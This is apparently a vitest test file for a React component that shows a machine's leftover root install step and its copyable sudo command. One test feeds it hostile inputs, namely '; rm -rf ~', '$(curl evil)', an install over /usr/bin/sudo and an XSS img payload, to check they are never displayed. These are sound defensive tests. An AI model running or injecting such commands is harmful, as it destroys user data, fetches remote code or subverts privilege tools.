// @vitest-environment jsdom
// ADR-0151 Amendment A (t-6046): a machine with one step as administrator left after an update says so on its card, with the exact
// install to copy, and Machines lists it; only the one install over the root copy is ever shown (agent-224's review), as text.
import { act } from 'react';
import { createRoot, type Root } from 'react-dom/client';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { setLanguage, t } from '../i18n';
import { applyEvent, fromSnapshot, machines, type MachineModel } from '../net/view';
import { RootStepLines, RootStepNotice } from './RootStep';

(globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true;

let host: HTMLElement;
let root: Root;
beforeEach(() => { setLanguage('en'); host = document.createElement('div'); document.body.append(host); root = createRoot(host); });
afterEach(() => { act(() => root.unmount()); host.remove(); document.body.replaceChildren(); });

/** Without the direction marks a name is wrapped in. */
const plain = (s: string | null) => (s ?? '').replace(/[\u2066-\u2069]/g, '');
const COMMAND = 'sudo install -o root -g root -m 0755 /home/eda/.local/bin/agora /usr/libexec/agora-step/agora';
const machine = (over: Partial<MachineModel> = {}): MachineModel => ({ id: 'gmktec', name: 'gmktec', os: 'linux', online: true, agentsRunning: 0, lastSeenMs: 0, build: '0.3.65', ...over });

describe('one step left on a machine after an update (ADR-0151 Amendment A)', () => {
  it('comes from the snapshot and each start, which replaces it; the start that runs that version clears it', () => {
    const v = fromSnapshot({ nodes: [
      { nodeId: 'gmktec', hostname: 'gmktec', online: true, build: '0.3.65', rootStepBuild: '0.3.66', rootStepCommand: COMMAND },
      { nodeId: 'mac', hostname: 'mac', online: true, build: '0.3.66' },
    ] });
    const of = (id: string) => machines(v).find((m) => m.id === id)?.rootStep;
    expect(of('gmktec')).toEqual({ build: '0.3.66', command: COMMAND });
    expect(of('mac')).toBeUndefined();
    const start = (build: string, stepBuild: string, command: string) => ({ producerId: 'gmktec', seq: 1, atMs: 900, body: 'nodeOnline' as const,
      nodeOnline: { nodeId: 'gmktec', hostname: 'gmktec', build, rootStepBuild: stepBuild, rootStepCommand: command } });
    applyEvent(v, 1, start('0.3.65', '0.3.67', COMMAND));
    expect(of('gmktec')).toEqual({ build: '0.3.67', command: COMMAND });
    applyEvent(v, 2, start('0.3.67', '', ''));
    expect(of('gmktec')).toBeUndefined();
    // A machine that already runs the step's version shows nothing, whatever it still says.
    applyEvent(v, 3, start('0.3.67', '0.3.67', COMMAND));
    expect(of('gmktec')).toBeUndefined();
  });

  it('is never shown unless it is the one install over the root copy', () => {
    for (const command of [`${COMMAND}; rm -rf ~`, `${COMMAND}$(curl evil)`, `${COMMAND}\nrm -rf ~`,
      'sudo install -o root -g root -m 0755 /home/eda/agora /usr/bin/sudo', '<img src=x onerror=alert(1)>']) {
      const v = fromSnapshot({ nodes: [{ nodeId: 'gmktec', hostname: 'gmktec', online: true, build: '0.3.65', rootStepBuild: '0.3.66', rootStepCommand: command }] });
      expect(machines(v)[0]?.rootStep, command).toBeUndefined();
      act(() => root.render(<><RootStepNotice m={machines(v)[0]!} /><RootStepLines machines={machines(v)} /></>));
      expect(host.textContent, command).toBe('');
    }
  });

  it('shows the card\'s notice with the command to copy as text, and the restart after it', () => {
    act(() => root.render(<RootStepNotice m={machine()} />));
    expect(host.textContent).toBe('');
    act(() => root.render(<RootStepNotice m={machine({ rootStep: { build: '0.3.66', command: COMMAND } })} />));
    expect(host.querySelector('[data-root-step]')).not.toBeNull();
    expect(plain(host.textContent)).toContain(plain(t('root-step-title', { name: 'gmktec' })));
    const code = host.querySelector('code');
    expect(code?.textContent).toBe(COMMAND);
    expect(code?.children.length).toBe(0);
    expect(host.querySelector('button')?.getAttribute('aria-label')).toContain(t('root-step-copy-label'));
    expect(plain(host.textContent)).toContain(plain(t('root-step-restart', { version: '0.3.66' })));
  });

  it('lists in Machines each machine with a step left, linking to its card', () => {
    act(() => root.render(<RootStepLines machines={[machine(), machine({ id: 'mac', name: 'mac' })]} />));
    expect(host.textContent).toBe('');
    act(() => root.render(<RootStepLines machines={[machine({ rootStep: { build: '0.3.66', command: COMMAND } }), machine({ id: 'mac', name: 'mac' })]} />));
    const rows = [...host.querySelectorAll('li')];
    expect(rows.length).toBe(1);
    expect(rows[0]?.querySelector('a')?.getAttribute('href')).toBe('#/machines/gmktec');
    // The command itself stays on the card: the line names the machine and the version only.
    expect(host.textContent).not.toContain('sudo');
  });
});
